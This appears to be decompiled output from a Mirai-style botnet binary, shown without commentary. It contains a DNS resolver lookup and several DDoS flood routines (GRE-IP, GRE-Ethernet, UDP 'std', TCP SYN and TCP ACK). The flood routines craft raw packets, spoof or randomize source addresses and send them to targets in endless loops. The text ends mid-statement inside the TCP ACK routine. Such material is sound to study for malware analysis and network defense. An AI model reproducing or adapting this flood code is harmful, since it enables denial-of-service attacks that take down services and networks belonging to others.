void get_dns_resolver(void)

{
  char *__file;
  int iVar1;
  ssize_t sVar2;
  undefined4 uVar3;
  uint32_t __hostlong;
  int iVar4;
  uint uVar5;
  byte *pbVar6;
  bool bVar7;
  char local_830 [32];
  byte abStack_810 [2048];
  
  table_unlock_val(0x16);
  __file = (char *)table_retrieve_val(0x16,0);
  iVar1 = open(__file,0);
  table_lock_val(0x16);
  if (-1 < iVar1) {
    sVar2 = read(iVar1,abStack_810,0x800);
    close(iVar1);
    table_unlock_val(0x17);
    uVar3 = table_retrieve_val(0x17,0);
    iVar1 = util_stristr(abStack_810,sVar2,uVar3);
    table_lock_val(0x17);
    if ((iVar1 != -1) && (iVar1 < sVar2)) {
      uVar5 = (uint)abStack_810[iVar1];
      iVar4 = iVar1;
      if (uVar5 == 0x20 || uVar5 == 9) {
        iVar4 = iVar1 + 1;
        if (iVar4 < sVar2) {
          pbVar6 = abStack_810 + iVar1;
          do {
            pbVar6 = pbVar6 + 1;
            uVar5 = (uint)*pbVar6;
            if (uVar5 != 9 && uVar5 != 0x20) goto LAB_00011240;
            iVar4 = iVar4 + 1;
          } while (sVar2 != iVar4);
        }
      }
      else {
LAB_00011240:
        pbVar6 = abStack_810 + iVar4;
        while( true ) {
          bVar7 = 0x2d < uVar5;
          if (uVar5 != 0x2e) {
            bVar7 = 8 < uVar5 - 0x30;
          }
          if ((bVar7 && (uVar5 != 0x2e && uVar5 - 0x30 != 9)) || (iVar4 == sVar2 + -1)) {
            util_memcpy(local_830,abStack_810 + iVar1,iVar4 - iVar1);
            local_830[iVar4 - iVar1] = '\0';
            inet_addr(local_830);
            return;
          }
          iVar4 = iVar4 + 1;
          if (sVar2 <= iVar4) break;
          pbVar6 = pbVar6 + 1;
          uVar5 = (uint)*pbVar6;
        }
      }
    }
  }
  uVar5 = rand_next();
  uVar5 = uVar5 & 3;
  if (uVar5 == 2) {
    htonl(DAT_00011344);
    return;
  }
  if (uVar5 == 3) {
    htonl(DAT_00011340);
    return;
  }
  __hostlong = DAT_00011338;
  if (uVar5 == 1) {
    __hostlong = DAT_0001133c;
  }
  htonl(__hostlong);
  return;
}

// ---- attack_method_greip @ 00011348 ----

void attack_method_greip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  ushort __hostshort;
  ushort __hostshort_00;
  ushort __hostshort_01;
  uint16_t uVar7;
  undefined2 uVar8;
  short sVar9;
  void *pvVar10;
  uint uVar11;
  int iVar12;
  int __fd;
  int iVar13;
  undefined1 *puVar14;
  undefined4 uVar15;
  uint32_t uVar16;
  uint uVar17;
  sockaddr *__addr;
  void *__buf;
  int local_2c [2];
  
  pvVar10 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_000118d4);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,DAT_000118d4);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,DAT_000118d4);
  uVar11 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  cVar6 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar12 = attack_get_opt_int(param_3,param_4,0x19,
                              **(undefined4 **)(DAT_000118d8 + 0x11468 + DAT_000118dc));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar13 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar13 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar13 = local_2c[0];
          puVar14 = (undefined1 *)calloc(DAT_000118e0,4);
          *(undefined1 **)((int)pvVar10 + iVar13 * 4) = puVar14;
          puVar14[1] = uVar2;
          *puVar14 = 0x45;
          uVar7 = htons((short)uVar11 + 0x34);
          *(uint16_t *)(puVar14 + 2) = uVar7;
          uVar7 = htons(__hostshort);
          puVar14[8] = uVar3;
          *(uint16_t *)(puVar14 + 4) = uVar7;
          if (cVar4 != '\0') {
            uVar7 = htons(0x4000);
            *(uint16_t *)(puVar14 + 6) = uVar7;
          }
          puVar14[9] = 0x2f;
          *(int *)(puVar14 + 0xc) = iVar12;
          *(undefined4 *)(puVar14 + 0x10) = *(undefined4 *)(param_2 + local_2c[0] * 0x18 + 0x10);
          uVar7 = htons(0x800);
          *(uint16_t *)(puVar14 + 0x16) = uVar7;
          puVar14[0x19] = uVar2;
          puVar14[0x18] = 0x45;
          uVar7 = htons((uint16_t)(((uVar11 & 0xffff) + 0x1c) * 0x10000 >> 0x10));
          *(uint16_t *)(puVar14 + 0x1a) = uVar7;
          uVar7 = htons(~__hostshort);
          puVar14[0x20] = uVar3;
          *(uint16_t *)(puVar14 + 0x1c) = uVar7;
          if (cVar4 != '\0') {
            uVar7 = htons(0x4000);
            *(uint16_t *)(puVar14 + 0x1e) = uVar7;
          }
          puVar14[0x21] = 0x11;
          iVar13 = rand_next();
          *(int *)(puVar14 + 0x24) = iVar13;
          if (cVar6 == '\0') {
            iVar13 = 0x3ff - iVar13;
          }
          else {
            iVar13 = *(int *)(puVar14 + 0x10);
          }
          *(int *)(puVar14 + 0x28) = iVar13;
          uVar7 = htons(__hostshort_00);
          *(uint16_t *)(puVar14 + 0x2c) = uVar7;
          uVar7 = htons(__hostshort_01);
          *(uint16_t *)(puVar14 + 0x2e) = uVar7;
          uVar7 = htons((uint16_t)(((uVar11 & 0xffff) + 8) * 0x10000 >> 0x10));
          local_2c[0] = local_2c[0] + 1;
          *(uint16_t *)(puVar14 + 0x30) = uVar7;
        } while (local_2c[0] < (int)param_1);
      }
      uVar1 = DAT_000118d4;
      do {
        do {
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar13 = param_2 + local_2c[0] * 0x18;
          __buf = *(void **)((int)pvVar10 + local_2c[0] * 4);
          if (*(byte *)(iVar13 + 0x14) < 0x20) {
            uVar16 = ntohl(*(uint32_t *)(iVar13 + 0x10));
            uVar17 = rand_next();
            uVar16 = htonl(uVar16 + (uVar17 >> *(sbyte *)(param_2 + local_2c[0] * 0x18 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar16;
            if (iVar12 != -1) goto LAB_00011718;
LAB_00011834:
            uVar15 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar15;
            if (__hostshort != uVar1) goto LAB_00011724;
LAB_00011848:
            sVar9 = rand_next();
            *(short *)((int)__buf + 4) = sVar9;
            *(short *)((int)__buf + 0x1c) = 999 - sVar9;
            if (__hostshort_00 != uVar1) goto LAB_00011730;
LAB_00011870:
            uVar8 = rand_next();
            *(undefined2 *)((int)__buf + 0x2c) = uVar8;
            if (__hostshort_01 != uVar1) goto LAB_0001173c;
LAB_00011884:
            uVar8 = rand_next();
            *(undefined2 *)((int)__buf + 0x2e) = uVar8;
            if (cVar6 != '\0') {
              uVar15 = *(undefined4 *)((int)__buf + 0x10);
              goto LAB_0001174c;
            }
LAB_0001189c:
            uVar15 = rand_next();
            *(undefined4 *)((int)__buf + 0x28) = uVar15;
          }
          else {
            if (iVar12 == -1) goto LAB_00011834;
LAB_00011718:
            if (__hostshort == uVar1) goto LAB_00011848;
LAB_00011724:
            if (__hostshort_00 == uVar1) goto LAB_00011870;
LAB_00011730:
            if (__hostshort_01 == uVar1) goto LAB_00011884;
LAB_0001173c:
            if (cVar6 == '\0') goto LAB_0001189c;
            uVar15 = *(undefined4 *)((int)__buf + 0x10);
LAB_0001174c:
            *(undefined4 *)((int)__buf + 0x28) = uVar15;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x34,uVar11);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar8 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar8;
          *(undefined2 *)((int)__buf + 0x22) = 0;
          uVar8 = checksum_generic((int)__buf + 0x18,0x14);
          *(undefined2 *)((int)__buf + 0x22) = uVar8;
          *(undefined2 *)((int)__buf + 0x32) = 0;
          uVar8 = checksum_tcpudp((int)__buf + 0x18,(int)__buf + 0x2c,
                                  *(undefined2 *)((int)__buf + 0x30),uVar11 + 8);
          *(undefined2 *)((int)__buf + 0x32) = uVar8;
          __addr = (sockaddr *)(param_2 + local_2c[0] * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_2c[0] * 0x18) = 2;
          sendto(__fd,__buf,uVar11 + 0x34,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_greeth @ 000118e4 ----

void attack_method_greeth(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  char cVar6;
  ushort __hostshort;
  ushort __hostshort_00;
  ushort __hostshort_01;
  uint16_t uVar7;
  undefined2 uVar8;
  short sVar9;
  void *pvVar10;
  uint uVar11;
  int iVar12;
  int __fd;
  int iVar13;
  undefined1 *puVar14;
  undefined4 uVar15;
  uint32_t uVar16;
  uint uVar17;
  int iVar18;
  sockaddr *__addr;
  void *__buf;
  int local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  pvVar10 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_00011eec);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,DAT_00011eec);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,DAT_00011eec);
  uVar11 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  cVar6 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar12 = attack_get_opt_int(param_3,param_4,0x19,
                              **(undefined4 **)(DAT_00011ef0 + 0x11a04 + DAT_00011ef4));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_38 = 1;
    iVar13 = setsockopt(__fd,0,3,&local_38,4);
    if (iVar13 != -1) {
      local_38 = 0;
      if (param_1 != 0) {
        do {
          iVar13 = local_38;
          puVar14 = (undefined1 *)calloc(DAT_00011efc,4);
          *(undefined1 **)((int)pvVar10 + iVar13 * 4) = puVar14;
          *puVar14 = 0x45;
          puVar14[1] = uVar2;
          uVar7 = htons((short)uVar11 + 0x42);
          *(uint16_t *)(puVar14 + 2) = uVar7;
          uVar7 = htons(__hostshort);
          puVar14[8] = uVar3;
          *(uint16_t *)(puVar14 + 4) = uVar7;
          if (cVar4 != '\0') {
            uVar7 = htons(0x4000);
            *(uint16_t *)(puVar14 + 6) = uVar7;
          }
          puVar14[9] = 0x2f;
          *(int *)(puVar14 + 0xc) = iVar12;
          uVar15 = DAT_00011ef8;
          *(undefined4 *)(puVar14 + 0x10) = *(undefined4 *)(param_2 + local_38 * 0x18 + 0x10);
          uVar7 = htons((uint16_t)uVar15);
          *(uint16_t *)(puVar14 + 0x16) = uVar7;
          uVar7 = htons(0x800);
          puVar14[0x26] = 0x45;
          *(uint16_t *)(puVar14 + 0x24) = uVar7;
          puVar14[0x27] = uVar2;
          uVar7 = htons((uint16_t)(((uVar11 & 0xffff) + 0x1c) * 0x10000 >> 0x10));
          *(uint16_t *)(puVar14 + 0x28) = uVar7;
          uVar7 = htons(~__hostshort);
          puVar14[0x2e] = uVar3;
          *(uint16_t *)(puVar14 + 0x2a) = uVar7;
          if (cVar4 != '\0') {
            uVar7 = htons(0x4000);
            *(uint16_t *)(puVar14 + 0x2c) = uVar7;
          }
          puVar14[0x2f] = 0x11;
          iVar13 = rand_next();
          *(short *)(puVar14 + 0x34) = (short)((uint)iVar13 >> 0x10);
          if (cVar6 == '\0') {
            iVar18 = 0x3ff - iVar13;
          }
          else {
            iVar18 = *(int *)(puVar14 + 0x10);
          }
          *(short *)(puVar14 + 0x36) = (short)iVar18;
          *(short *)(puVar14 + 0x38) = (short)((uint)iVar18 >> 0x10);
          *(short *)(puVar14 + 0x32) = (short)iVar13;
          uVar7 = htons(__hostshort_00);
          *(uint16_t *)(puVar14 + 0x3a) = uVar7;
          uVar7 = htons(__hostshort_01);
          *(uint16_t *)(puVar14 + 0x3c) = uVar7;
          uVar7 = htons((uint16_t)(((uVar11 & 0xffff) + 8) * 0x10000 >> 0x10));
          local_38 = local_38 + 1;
          *(uint16_t *)(puVar14 + 0x3e) = uVar7;
        } while (local_38 < (int)param_1);
      }
      uVar1 = DAT_00011eec;
      do {
        do {
          local_38 = 0;
        } while (param_1 == 0);
        do {
          iVar13 = param_2 + local_38 * 0x18;
          __buf = *(void **)((int)pvVar10 + local_38 * 4);
          if (*(byte *)(iVar13 + 0x14) < 0x20) {
            uVar16 = ntohl(*(uint32_t *)(iVar13 + 0x10));
            uVar17 = rand_next();
            uVar16 = htonl(uVar16 + (uVar17 >> *(sbyte *)(param_2 + local_38 * 0x18 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar16;
            if (iVar12 == -1) goto LAB_00011e58;
LAB_00011ce4:
            if (__hostshort != uVar1) goto LAB_00011cf0;
LAB_00011e6c:
            sVar9 = rand_next();
            *(short *)((int)__buf + 4) = sVar9;
            *(short *)((int)__buf + 0x2a) = 999 - sVar9;
            if (__hostshort_00 == uVar1) goto LAB_00011e94;
LAB_00011cfc:
            if (__hostshort_01 != uVar1) goto LAB_00011d08;
LAB_00011ea8:
            uVar8 = rand_next();
            *(undefined2 *)((int)__buf + 0x3c) = uVar8;
            if (cVar6 == '\0') goto LAB_00011ec0;
            uVar15 = *(undefined4 *)((int)__buf + 0x10);
          }
          else {
            if (iVar12 != -1) goto LAB_00011ce4;
LAB_00011e58:
            uVar15 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar15;
            if (__hostshort == uVar1) goto LAB_00011e6c;
LAB_00011cf0:
            if (__hostshort_00 != uVar1) goto LAB_00011cfc;
LAB_00011e94:
            uVar8 = rand_next();
            *(undefined2 *)((int)__buf + 0x3a) = uVar8;
            if (__hostshort_01 == uVar1) goto LAB_00011ea8;
LAB_00011d08:
            if (cVar6 == '\0') {
LAB_00011ec0:
              uVar15 = rand_next();
            }
            else {
              uVar15 = *(undefined4 *)((int)__buf + 0x10);
            }
          }
          *(undefined4 *)((int)__buf + 0x36) = uVar15;
          local_34 = rand_next();
          local_30 = rand_next();
          local_2c = rand_next();
          util_memcpy((int)__buf + 0x18,&local_34,4);
          util_memcpy((int)__buf + 0x1e,&local_30,4);
          util_memcpy((int)__buf + 0x1c,&local_2c,2);
          util_memcpy((int)__buf + 0x22,(int)&local_2c + 2,2);
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x42,uVar11);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar8 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar8;
          *(undefined2 *)((int)__buf + 0x30) = 0;
          uVar8 = checksum_generic((int)__buf + 0x26,0x14);
          *(undefined2 *)((int)__buf + 0x30) = uVar8;
          *(undefined2 *)((int)__buf + 0x40) = 0;
          uVar8 = checksum_tcpudp((int)__buf + 0x26,(int)__buf + 0x3a,
                                  *(undefined2 *)((int)__buf + 0x3e),uVar11 + 8);
          *(undefined2 *)((int)__buf + 0x40) = uVar8;
          __addr = (sockaddr *)(param_2 + local_38 * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((int)__buf + 0x10);
          *(undefined4 *)(param_2 + local_38 * 0x18) = 2;
          sendto(__fd,__buf,uVar11 + 0x42,0x4000,__addr,0x10);
          local_38 = local_38 + 1;
        } while (local_38 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_std @ 00011f00 ----

void attack_method_std(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort __hostshort;
  ushort __hostshort_00;
  uint16_t uVar2;
  void *pvVar3;
  void *pvVar4;
  uint uVar5;
  void *pvVar6;
  int __fd;
  uint32_t uVar7;
  uint uVar8;
  int *piVar9;
  size_t sVar10;
  undefined4 *puVar11;
  bool bVar12;
  undefined4 *local_50;
  uint16_t local_48;
  sockaddr local_38;
  
  pvVar3 = calloc(param_1,4);
  pvVar4 = calloc(param_1,4);
  uVar8 = DAT_000121c0;
  __hostshort = attack_get_opt_int(param_3,param_4,7,DAT_000121c0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,uVar8);
  uVar5 = attack_get_opt_int(param_3,param_4,0,0x400);
  cVar1 = attack_get_opt_int(param_3,param_4,1);
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  if (__hostshort_00 == uVar8) {
    local_48 = rand_next();
  }
  else {
    local_48 = htons(__hostshort_00);
  }
  if (param_1 != 0) {
    piVar9 = (int *)((int)pvVar4 + -4);
    sVar10 = 0;
    puVar11 = (undefined4 *)((int)pvVar3 + -4);
    do {
      while( true ) {
        pvVar6 = calloc(DAT_000121c0,1);
        bVar12 = __hostshort == DAT_000121c0;
        puVar11 = puVar11 + 1;
        *puVar11 = pvVar6;
        if (bVar12) {
          uVar2 = rand_next();
        }
        else {
          uVar2 = htons(__hostshort);
        }
        *(uint16_t *)param_2->sa_data = uVar2;
        __fd = socket(2,2,0);
        piVar9 = piVar9 + 1;
        *piVar9 = __fd;
        if (__fd == -1) {
          return;
        }
        local_38.sa_data._0_2_ = local_48;
        local_38.sa_family = 2;
        local_38.sa_data[2] = '\0';
        local_38.sa_data[3] = '\0';
        local_38.sa_data[4] = '\0';
        local_38.sa_data[5] = '\0';
        bind(__fd,&local_38,0x10);
        if ((byte)param_2[1].sa_data[2] < 0x20) break;
        sVar10 = sVar10 + 1;
        connect(__fd,param_2,0x10);
        param_2 = (sockaddr *)(param_2[1].sa_data + 6);
        if (sVar10 == param_1) goto LAB_00012098;
      }
      uVar7._0_2_ = param_2[1].sa_family;
      uVar7._2_1_ = param_2[1].sa_data[0];
      uVar7._3_1_ = param_2[1].sa_data[1];
      uVar7 = ntohl(uVar7);
      uVar8 = rand_next();
      uVar7 = htonl(uVar7 + (uVar8 >> param_2[1].sa_data[2]));
      sVar10 = sVar10 + 1;
      *(uint32_t *)(param_2->sa_data + 2) = uVar7;
      connect(__fd,param_2,0x10);
      param_2 = (sockaddr *)(param_2[1].sa_data + 6);
    } while (sVar10 != param_1);
  }
LAB_00012098:
  local_50 = (undefined4 *)((int)pvVar3 + -4);
  uVar5 = uVar5 & 0xffff;
  while (param_1 != 0) {
    while (cVar1 == '\0') {
      sVar10 = 0;
      piVar9 = (int *)((int)pvVar4 + -4);
      puVar11 = local_50;
      do {
        puVar11 = puVar11 + 1;
        piVar9 = piVar9 + 1;
        sVar10 = sVar10 + 1;
        send(*piVar9,(void *)*puVar11,uVar5,0x4000);
      } while (sVar10 != param_1);
      if (param_1 == 0) goto LAB_000120f0;
    }
    sVar10 = 0;
    piVar9 = (int *)((int)pvVar4 + -4);
    puVar11 = local_50;
    do {
      puVar11 = puVar11 + 1;
      pvVar3 = (void *)*puVar11;
      rand_str(pvVar3,uVar5);
      sVar10 = sVar10 + 1;
      piVar9 = piVar9 + 1;
      send(*piVar9,pvVar3,uVar5,0x4000);
    } while (sVar10 != param_1);
  }
LAB_000120f0:
  do {
  } while( true );
}

// ---- attack_method_tcpsyn @ 000121c4 ----
void attack_method_tcpsyn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  ushort __hostshort;
  ushort __hostshort_00;
  ushort __hostshort_01;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  uint16_t uVar12;
  undefined2 uVar13;
  void *pvVar14;
  uint uVar15;
  uint uVar16;
  int iVar17;
  int __fd;
  int iVar18;
  undefined1 *puVar19;
  uint32_t uVar20;
  uint uVar21;
  undefined4 uVar22;
  sockaddr *__addr;
  void *__buf;
  int local_2c [2];
  
  pvVar14 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_000127a0);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,DAT_000127a0);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,DAT_000127a0);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,DAT_000127a0);
  uVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar5 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar6 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,
                             **(undefined4 **)(DAT_000127a4 + 0x12374 + DAT_000127a8));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar18 = local_2c[0];
          puVar19 = (undefined1 *)calloc(0x80,1);
          *(undefined1 **)((int)pvVar14 + iVar18 * 4) = puVar19;
          *puVar19 = 0x45;
          puVar19[1] = uVar2;
          uVar12 = htons(0x3c);
          *(uint16_t *)(puVar19 + 2) = uVar12;
          uVar12 = htons(__hostshort);
          *(uint16_t *)(puVar19 + 4) = uVar12;
          puVar19[8] = uVar3;
          if (cVar4 != '\0') {
            uVar12 = htons(0x4000);
            *(uint16_t *)(puVar19 + 6) = uVar12;
          }
          puVar19[9] = 6;
          uVar22 = *(undefined4 *)(param_2 + local_2c[0] * 0x18 + 0x10);
          *(int *)(puVar19 + 0xc) = iVar17;
          *(undefined4 *)(puVar19 + 0x10) = uVar22;
          uVar12 = htons(__hostshort_00);
          *(uint16_t *)(puVar19 + 0x14) = uVar12;
          uVar12 = htons(__hostshort_01);
          *(uint16_t *)(puVar19 + 0x16) = uVar12;
          uVar12 = htons((uint16_t)uVar15);
          *(short *)(puVar19 + 0x28) = (short)DAT_000127ac;
          *(ushort *)(puVar19 + 0x20) =
               (uVar10 & 1) << 8 | 0xa0 | (uVar9 & 1) << 9 | (uVar8 & 1) << 10 | (uVar7 & 1) << 0xb
               | (uVar6 & 1) << 0xc | (uVar5 & 1) << 0xd | *(ushort *)(puVar19 + 0x20) & 0xc00f;
          *(uint *)(puVar19 + 0x18) = (uint)uVar12;
          uVar11 = rand_next();
          uVar12 = htons((uVar11 & 0xf) + 0x578);
          uVar22 = DAT_000127b0;
          *(uint16_t *)(puVar19 + 0x2a) = uVar12;
          *(undefined4 *)(puVar19 + 0x2c) = uVar22;
          uVar22 = rand_next();
          *(undefined4 *)(puVar19 + 0x34) = 0;
          local_2c[0] = local_2c[0] + 1;
          *(undefined4 *)(puVar19 + 0x38) = DAT_000127b4;
          *(undefined4 *)(puVar19 + 0x30) = uVar22;
        } while (local_2c[0] < (int)param_1);
      }
      uVar1 = DAT_000127a0;
      do {
        do {
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          iVar18 = param_2 + local_2c[0] * 0x18;
          __buf = *(void **)((int)pvVar14 + local_2c[0] * 4);
          if (*(byte *)(iVar18 + 0x14) < 0x20) {
            uVar20 = ntohl(*(uint32_t *)(iVar18 + 0x10));
            uVar21 = rand_next();
            uVar20 = htonl(uVar20 + (uVar21 >> *(sbyte *)(param_2 + local_2c[0] * 0x18 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar20;
          }
          if (iVar17 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar22;
          }
          if (__hostshort == uVar1) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar13;
          }
          if (__hostshort_00 == uVar1) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar13;
          }
          if (__hostshort_01 == uVar1) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar13;
          }
          if (uVar15 == uVar1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar22;
          }
          if (uVar16 == uVar1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar22;
          }
          if ((uVar5 & 0xff) != 0) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar13;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar13 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 0x24) = 0;
          *(undefined2 *)((int)__buf + 10) = uVar13;
          uVar12 = htons(0x28);
          uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,uVar12,0x28);
          __addr = (sockaddr *)(param_2 + local_2c[0] * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x24) = uVar13;
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_tcpack @ 000127b8 ----
void attack_method_tcpack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  size_t __nmemb;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  char cVar5;
  ushort __hostshort;
  ushort __hostshort_00;
  ushort __hostshort_01;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  undefined2 uVar12;
  uint16_t uVar13;
  void *pvVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  int __fd;
  int iVar19;
  undefined1 *puVar20;
  uint32_t uVar21;
  uint uVar22;
  undefined4 uVar23;
  sockaddr *__addr;
  void *__buf;
  int local_2c [2];
  
  pvVar14 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_00012e04);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,DAT_00012e04);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,DAT_00012e04);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,DAT_00012e04);
  uVar16 = attack_get_opt_int(param_3,param_4,0x12,DAT_00012e04);
  uVar6 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar8 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0x10,0);
  uVar17 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  iVar18 = attack_get_opt_ip(param_3,param_4,0x19,
                             **(undefined4 **)(DAT_00012e08 + 0x1299c + DAT_00012e0c));
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,local_2c,4);
    __nmemb = DAT_00012e10;
    if (iVar19 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          iVar19 = local_2c[0];
          puVar20 = (undefined1 *)calloc(__nmemb,1);
          *(undefined1 **)((int)pvVar14 + iVar19 * 4) = puVar20;
          *puVar20 = 0x45;
          puVar20[1] = uVar2;
          uVar13 = htons((uint16_t)(((uVar17 & 0xffff) + 0x28) * 0x10000 >> 0x10));
          *(uint16_t *)(puVar20 + 2) = uVar13;
          uVar13 = htons(__hostshort);
          *(uint16_t *)(puVar20 + 4) = uVar13;
          puVar20[8] = uVar3;
          if (cVar4 != '\0') {
            uVar13 = htons(0x4000);
            *(uint16_t *)(puVar20 + 6) = uVar13;
          }
          puVar20[9] = 6;
          uVar23 = *(undefined4 *)(param_2 + local_2c[0] * 0x18 + 0x10);
          *(int *)(puVar20 + 0xc) = iVar18;
          *(undefined4 *)(puVar20 + 0x10) = uVar23;
          uVar13 = htons(__hostshort_00);
          *(uint16_t *)(puVar20 + 0x14) = uVar13;
          uVar13 = htons(__hostshort_01);
          *(uint16_t *)(puVar20 + 0x16) = uVar13;
          uVar13 = htons((uint16_t)uVar15);
          *(uint *)(puVar20 + 0x18) = (uint)uVar13;
          *(ushort *)(puVar20 + 0x20) =
